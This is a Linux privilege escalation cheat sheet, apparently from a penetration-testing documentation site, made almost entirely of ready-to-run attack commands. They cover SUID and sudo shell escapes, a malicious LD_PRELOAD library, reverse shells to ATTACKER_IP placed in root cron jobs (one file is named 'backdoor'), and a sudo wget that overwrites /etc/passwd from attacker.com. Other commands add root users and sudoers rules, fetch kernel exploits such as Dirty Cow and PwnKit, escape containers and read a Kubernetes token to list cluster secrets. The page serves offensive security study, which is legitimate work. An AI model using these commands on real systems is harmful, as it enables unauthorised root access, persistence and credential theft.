---
title: "Linux Privilege Escalation Cheat Sheet: Sudo, SUID, Capabilities"
description: >-
  Linux privilege escalation commands for sudo, SUID, capabilities, cron, containers and restricted shells, plus local console password recovery.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Linux Privilege Escalation

{% hint style="info" %}
**What is Linux Privilege Escalation?**

Linux privilege escalation crosses a user or service boundary through misconfiguration or a vulnerable component. Useful leads include privileged executables, writable files consumed by privileged jobs and delegated command rights. Verify ownership, execution context and actual write access before treating a discovery as an escalation path.
{% endhint %}

Enumeration output must be interpreted with the effective UID, groups and namespace context. Kernel version strings alone do not establish exploitability.

<details open>

<summary>Enumeration</summary>

{% code title="Basic identity and kernel info" overflow="wrap" %}
```bash
id && whoami && hostname && uname -a
```
{% endcode %}

{% code title="List login-capable users" overflow="wrap" %}
```bash
cat /etc/passwd | grep -v nologin | grep -v false
```
{% endcode %}

{% code title="List sudo privileges for current user — key privesc starting point" overflow="wrap" %}
```bash
sudo -l
```
{% endcode %}

{% code title="List all cron jobs" overflow="wrap" %}
```bash
cat /etc/crontab && ls -la /etc/cron.*
```
{% endcode %}

{% code title="Find all SUID binaries" overflow="wrap" %}
```bash
find / -perm -u=s -type f 2>/dev/null
```
{% endcode %}

{% code title="Find all SGID binaries" overflow="wrap" %}
```bash
find / -perm -g=s -type f 2>/dev/null
```
{% endcode %}

{% code title="Find binaries with Linux capabilities set" overflow="wrap" %}
```text
getcap -r / 2>/dev/null
```
{% endcode %}

{% code title="Find world-writable files" overflow="wrap" %}
```bash
find / -writable -type f 2>/dev/null | grep -v proc
```
{% endcode %}

{% code title="Check environment variables and shell history" overflow="wrap" %}
```bash
env && cat ~/.bash_history && cat ~/.bashrc
```
{% endcode %}

{% code title="Kernel version for exploit research" overflow="wrap" %}
```bash
cat /proc/version && cat /etc/issue && uname -r
```
{% endcode %}

{% code title="Running processes owned by root" overflow="wrap" %}
```bash
ps aux | grep root
```
{% endcode %}

{% code title="Listening ports — internal services not exposed externally" overflow="wrap" %}
```bash
ss -tlnp && netstat -tlnp 2>/dev/null
```
{% endcode %}

{% code title="Search readable config files for passwords" overflow="wrap" %}
```bash
find / -name "*.conf" -readable 2>/dev/null | xargs grep -l "password" 2>/dev/null
```
{% endcode %}

{% code title="Search a directory recursively for password references" overflow="wrap" %}
```bash
grep -Rni "password" /var/www 2>/dev/null
```
{% endcode %}

{% code title="Read sudoers file if accessible" overflow="wrap" %}
```bash
cat /etc/sudoers 2>/dev/null && cat /etc/sudoers.d/* 2>/dev/null
```
{% endcode %}

{% code title="Check home directory dotfiles for credentials" overflow="wrap" %}
```bash
ls -la /home/*/.*
```
{% endcode %}

{% code title="Find SSH private keys" overflow="wrap" %}
```bash
find / -name id_rsa -o -name id_ecdsa -o -name id_ed25519 2>/dev/null
```
{% endcode %}

</details>

<details open>

<summary>SUID / SGID Binaries (GTFOBins)</summary>

{% code title="find SUID — execute shell with SUID permissions" overflow="wrap" %}
```bash
/usr/bin/find . -exec /bin/sh -p \;
```
{% endcode %}

{% code title="vim SUID — spawn shell from within vim" overflow="wrap" %}
```text
vim -c ":!/bin/sh"
```
{% endcode %}

{% code title="python SUID — exec shell preserving SUID" overflow="wrap" %}
```bash
python3 -c "import os; os.execl('/bin/sh', 'sh', '-p')"
```
{% endcode %}

{% code title="perl SUID — exec shell" overflow="wrap" %}
```bash
perl -e 'exec "/bin/sh";'
```
{% endcode %}

{% code title="ruby SUID — exec shell" overflow="wrap" %}
```bash
ruby -e 'exec "/bin/sh"'
```
{% endcode %}

{% code title="awk SUID — system call to shell" overflow="wrap" %}
```bash
awk 'BEGIN {system("/bin/sh")}'
```
{% endcode %}

{% code title="less SUID — escape to shell via ! command" overflow="wrap" %}
```text
less /etc/passwd
!/bin/sh
```
{% endcode %}

{% code title="nmap (old versions) SUID interactive mode shell escape" overflow="wrap" %}
```bash
nmap --interactive
nmap> !sh
```
{% endcode %}

{% code title="bash SUID — -p flag preserves effective UID" overflow="wrap" %}
```bash
bash -p
```
{% endcode %}

{% code title="cp SUID — copy bash with SUID bit, then execute it" overflow="wrap" %}
```bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
/tmp/rootbash -p
```
{% endcode %}

{% code title="tar SUID — checkpoint action to execute shell" overflow="wrap" %}
```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
{% endcode %}

{% code title="node SUID — spawn shell" overflow="wrap" %}
```bash
node -e "require('child_process').spawn('/bin/sh', {
  stdio: [0,1,2]
})"
```
{% endcode %}

{% code title="env SUID — preserve effective UID" overflow="wrap" %}
```bash
env /bin/sh -p
```
{% endcode %}

{% code title="strace SUID — run shell under strace, preserving SUID" overflow="wrap" %}
```text
strace -o /dev/null /bin/sh -p
```
{% endcode %}

{% code title="tclsh SUID — exec shell with I/O redirection" overflow="wrap" %}
```text
tclsh
exec /bin/sh <@stdin >@stdout 2>@stderr
```
{% endcode %}

</details>

<details open>

<summary>Sudo Misconfigurations</summary>

{% code title="NOPASSWD vim — open shell from vim command mode" overflow="wrap" %}
```bash
# sudo -l output → (root) NOPASSWD: /bin/vim
sudo vim -c ":!/bin/bash"
```
{% endcode %}

{% code title="NOPASSWD find — execute shell via -exec" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/find
sudo find . -exec /bin/sh \; -quit
```
{% endcode %}

{% code title="NOPASSWD python3 — system call to bash" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/python3
sudo python3 -c "import os; os.system('/bin/bash')"
```
{% endcode %}

{% code title="NOPASSWD less — shell escape via ! in less pager" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/less
sudo less /etc/passwd
!/bin/sh
```
{% endcode %}

{% code title="Sudo -u#-1 bypass (CVE-2019-14287) — sudo &lt; 1.8.28" overflow="wrap" %}
```bash
# sudo -l → (ALL, !root) /bin/bash
# CVE-2019-14287: sudo < 1.8.28 bypass
sudo -u#-1 /bin/bash
```
{% endcode %}

{% code title="LD_PRELOAD abuse — requires env_keep in sudoers" overflow="wrap" %}
```bash
# LD_PRELOAD trick (requires env_keep += LD_PRELOAD in sudoers)
cat > /tmp/evil.c << EOF
#include <stdio.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setuid(0); setgid(0);
    system("/bin/bash");
}
EOF
gcc -fPIC -shared -nostartfiles -o /tmp/evil.so /tmp/evil.c
sudo LD_PRELOAD=/tmp/evil.so <allowed_command>
```
{% endcode %}

{% code title="NOPASSWD wget — overwrite /etc/passwd" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/wget
sudo wget http://attacker.com/passwd -O /etc/passwd
```
{% endcode %}

{% code title="NOPASSWD tee — append new root user to /etc/passwd" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/tee
echo "root2:$(openssl passwd -1 password):0:0:root:/root:/bin/bash" | sudo tee -a /etc/passwd
```
{% endcode %}

{% code title="Script path hijacking — inject into sourced file" overflow="wrap" %}
```bash
# sudo -l → (root) /bin/bash /path/to/script.sh
# If script sources a file in a writable dir:
echo "bash -i" > /writable/path/sourced.sh
```
{% endcode %}

{% code title="NOPASSWD git — pager escape to shell" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/git
sudo git -p help config
!/bin/sh
```
{% endcode %}

{% code title="NOPASSWD zip — unzip-command shell escape" overflow="wrap" %}
```text
# sudo -l → (root) NOPASSWD: /usr/bin/zip
TF=$(mktemp -u)
sudo zip $TF /etc/hosts -T --unzip-command="sh -c /bin/sh"
```
{% endcode %}

{% code title="NOPASSWD apt-get — Pre-Invoke hook to shell" overflow="wrap" %}
```bash
# sudo -l → (root) NOPASSWD: /usr/bin/apt-get
sudo apt-get update -o APT::Update::Pre-Invoke::="/bin/sh"
```
{% endcode %}

</details>

<details open>

<summary>Cron Job Exploitation</summary>

{% code title="Enumerate all cron jobs — look for writable scripts" overflow="wrap" %}
```bash
cat /etc/crontab
crontab -l
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
cat /var/spool/cron/crontabs/*
```
{% endcode %}

{% code title="Append reverse shell to world-writable cron script" overflow="wrap" %}
```bash
# If cron runs /opt/cleanup.sh as root and file is world-writable:
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /opt/cleanup.sh
```
{% endcode %}

{% code title="PATH hijacking — cron uses relative command name" overflow="wrap" %}
```bash
# If cron uses relative PATH and /tmp is writable:
# crontab: * * * * * backup.sh
export PATH=/tmp:$PATH
echo "#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" > /tmp/backup.sh
chmod +x /tmp/backup.sh
```
{% endcode %}

{% code title="tar wildcard injection via checkpoint flags" overflow="wrap" %}
```text
# Wildcard injection in cron tar command:
# * * * * * root tar czf /backup.tgz /opt/data/*
cd /opt/data
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh revshell.sh"
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" > revshell.sh
chmod +x revshell.sh
```
{% endcode %}

{% code title="Write new root cron job if cron.d is writable" overflow="wrap" %}
```bash
# Writable cron.d directory:
echo "* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" > /etc/cron.d/backdoor
```
{% endcode %}

</details>

<details open>

<summary>Writable File Exploitation</summary>

{% code title="Add new root user to writable /etc/passwd" overflow="wrap" %}
```bash
# /etc/passwd writable → add new root user
echo "hacker:$(openssl passwd -1 -salt xyz hacked):0:0:root:/root:/bin/bash" >> /etc/passwd
su hacker  # password: hacked
```
{% endcode %}

{% code title="Replace root hash in writable /etc/shadow" overflow="wrap" %}
```bash
# /etc/shadow writable → replace root password hash
python3 -c "import crypt; print(crypt.crypt('password', crypt.mksalt(crypt.METHOD_SHA512)))"
# Replace root hash in /etc/shadow
```
{% endcode %}

{% code title="Add NOPASSWD ALL to writable sudoers" overflow="wrap" %}
```bash
# /etc/sudoers writable → add NOPASSWD rule
echo "$(id -un) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
sudo bash
```
{% endcode %}

{% code title="Find root-owned world-writable files" overflow="wrap" %}
```bash
# Find files owned by root but writable by current user:
find / -user root -writable -type f 2>/dev/null | grep -v proc
```
{% endcode %}

{% code title="Append SSH public key to root authorized_keys" overflow="wrap" %}
```text
# Append SSH key to root authorized_keys (if ~/.ssh writable):
mkdir -p /root/.ssh
echo "<your_public_key>" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
```
{% endcode %}

</details>

<details open>

<summary>Linux Capabilities</summary>

{% code title="Enumerate and understand dangerous capabilities" overflow="wrap" %}
```text
# Find capabilities:
getcap -r / 2>/dev/null

# Dangerous capabilities:
# cap_setuid+ep → set UID to 0
# cap_net_raw+ep → raw socket access
# cap_sys_admin+ep → near-root
# cap_dac_read_search+ep → bypass file read checks
```
{% endcode %}

{% code title="python3 cap_setuid — set UID to 0 and spawn bash" overflow="wrap" %}
```bash
# python3 with cap_setuid+ep:
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```
{% endcode %}

{% code title="perl cap_setuid — escalate to root" overflow="wrap" %}
```bash
# perl with cap_setuid+ep:
perl -e 'use POSIX (setuid); POSIX::setuid(0); exec "/bin/bash";'
```
{% endcode %}

{% code title="vim cap_setuid — use Python to setuid and spawn shell" overflow="wrap" %}
```text
# vim with cap_setuid+ep:
vim -c ":py3 import os; os.setuid(0); os.execl('/bin/bash', 'bash', '-p')"
```
{% endcode %}

{% code title="node cap_setuid — set UID to 0 and spawn shell" overflow="wrap" %}
```bash
# node with cap_setuid+ep:
node -e "process.setuid(0); require('child_process').spawn('/bin/bash', {stdio: [0,1,2]})"
```
{% endcode %}

{% code title="tar cap_dac_read_search — read /etc/shadow" overflow="wrap" %}
```bash
# tar with cap_dac_read_search — read any file:
tar xf /etc/shadow -I cat
```
{% endcode %}

{% code title="openssl cap_setuid — load malicious engine to escalate" overflow="wrap" %}
```bash
# openssl with cap_setuid:
openssl req -engine /tmp/evil.so
```
{% endcode %}

</details>

<details open>

<summary>Kernel Exploits</summary>

{% code title="Dirty Cow CVE-2016-5195 — overwrite /etc/passwd via PTRACE_POKETEXT" overflow="wrap" %}
```bash
# Dirty Cow (CVE-2016-5195) — kernel < 4.8.3
# Overwrite any file (e.g., /etc/passwd)
wget https://github.com/firefart/dirtycow/raw/master/dirty.c
gcc -pthread dirty.c -o dirty -lcrypt
./dirty <password>
# Creates /etc/passwd entry for firefart:password with root UID
```
{% endcode %}

{% code title="Dirty Pipe CVE-2022-0847 — overwrite SUID binaries to add shell backdoor" overflow="wrap" %}
```bash
# Dirty Pipe (CVE-2022-0847) — kernel 5.8 to 5.16.11
# Overwrite read-only files
# PoC: https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits
./exploit /usr/bin/sudo
```
{% endcode %}

{% code title="PwnKit CVE-2021-4034 — pkexec out-of-bounds write → root" overflow="wrap" %}
```bash
# PwnKit (CVE-2021-4034) — pkexec privilege escalation
# Affects polkit pkexec 0.105 and earlier (most distros before Jan 2022)
# PoC: https://github.com/ly4k/PwnKit
./PwnKit  # spawns root shell
```
{% endcode %}

{% code title="overlayfs CVE-2023-0386 — FUSE + overlayfs SUID file bypass" overflow="wrap" %}
```bash
# overlayfs (CVE-2023-0386) — kernel < 6.2
# Unprivileged user namespace + overlayfs to escalate
# PoC: https://github.com/xkaneiki/CVE-2023-0386
./poc
```
{% endcode %}

{% code title="linux-exploit-suggester.sh — match kernel version to known exploits" overflow="wrap" %}
```bash
# Automated kernel exploit suggester:
wget https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh
bash linux-exploit-suggester.sh

# Alternatively, run on local machine:
bash les.sh --kernelmode --uname "$(uname -r)"
```
{% endcode %}

</details>

<details open>

<summary>Docker / Container Escape</summary>

{% code title="Detect Docker container and check if privileged" overflow="wrap" %}
```bash
# Check if inside Docker:
cat /proc/1/cgroup | grep docker
ls /.dockerenv

# Check if privileged:
cat /proc/self/status | grep -i cap
# CapEff: 0000003fffffffff = full capabilities (privileged)
```
{% endcode %}

{% code title="Privileged container: mount host drive and chroot" overflow="wrap" %}
```text
# Privileged container — mount host filesystem:
mkdir /mnt/host
mount /dev/sda1 /mnt/host
chroot /mnt/host bash
# Now in root shell on host filesystem
```
{% endcode %}

{% code title="docker.sock escape — launch new privileged container with host root mount" overflow="wrap" %}
```bash
# Docker socket escape (if /var/run/docker.sock is accessible):
ls -la /var/run/docker.sock

docker run -v /:/host --rm -it ubuntu chroot /host bash
# Spawns root shell on host via new privileged container
```
{% endcode %}

{% code title="cgroups v1 notify_on_release RCE as host root" overflow="wrap" %}
```text
# cgroups v1 notify_on_release escape (CVE-2022-0492 style):
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -1))
mkdir -p $d/w; echo 1 > $d/w/notify_on_release
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o; echo $t/c > $d/release_agent
echo "#!/bin/sh" > /c; echo "id > $t/o" >> /c; chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"; sleep 1; cat /o
```
{% endcode %}

{% code title="K8s service account token — enumerate cluster secrets" overflow="wrap" %}
```bash
# Kubernetes: extract service account token:
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Use token to call API server:
KUBE_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sSk -H "Authorization: Bearer $KUBE_TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```
{% endcode %}

</details>

<details open>

<summary>Restricted Shells</summary>

A remote command may bypass an interactive restricted-shell startup only when SSH policy permits it; it does not bypass a forced command. Replace `USER` and `HOST`.

{% code title="Discover commands available in the restricted Bash environment" overflow="wrap" %}
```bash
compgen -c
```
{% endcode %}

{% code title="Request Bash without its interactive startup files" overflow="wrap" %}
```bash
ssh -t USER@HOST 'bash --noprofile --norc'
```
{% endcode %}

{% code title="Restore a usable PATH after leaving the restricted shell" overflow="wrap" %}
```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```
{% endcode %}

At a Python prompt, `import os; os.system('/bin/bash')` uses the same process identity. The Python example under Sudo Misconfigurations gains privileges only when sudo policy grants them. Reuse the existing tar checkpoint example under SUID / SGID Binaries when that executable is available. Sources: [Bash restricted-shell behavior](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html), [OpenSSH client](https://man.openbsd.org/ssh).

</details>

<details open>

<summary>Local Console Password Recovery</summary>

Requires console access, permission to edit the GRUB boot entry, and an accessible root filesystem. Disk encryption still requires its unlock secret. In GRUB, press `e`, retain the existing kernel/root parameters, replace `ro` with `rw`, and append `init=/bin/bash` to the `linux` line. Boot the temporary entry with Ctrl-X or F10.

{% code title="Kernel parameters in the GRUB entry, not a shell command" overflow="wrap" %}
```text
rw init=/bin/bash
```
{% endcode %}

{% code title="Reset a local account from the recovery root shell" overflow="wrap" %}
```bash
mount -o remount,rw /
passwd USERNAME
sync
mount -o remount,ro /
/sbin/reboot -f
```
{% endcode %}

Boot normally afterward; the edited entry is temporary. Initramfs, separate filesystems, or SELinux can require the distribution's recovery procedure. Sources: [GRUB editing](https://www.gnu.org/software/grub/manual/grub/grub.html), [Linux kernel parameters](https://docs.kernel.org/admin-guide/kernel-parameters.html).

</details>
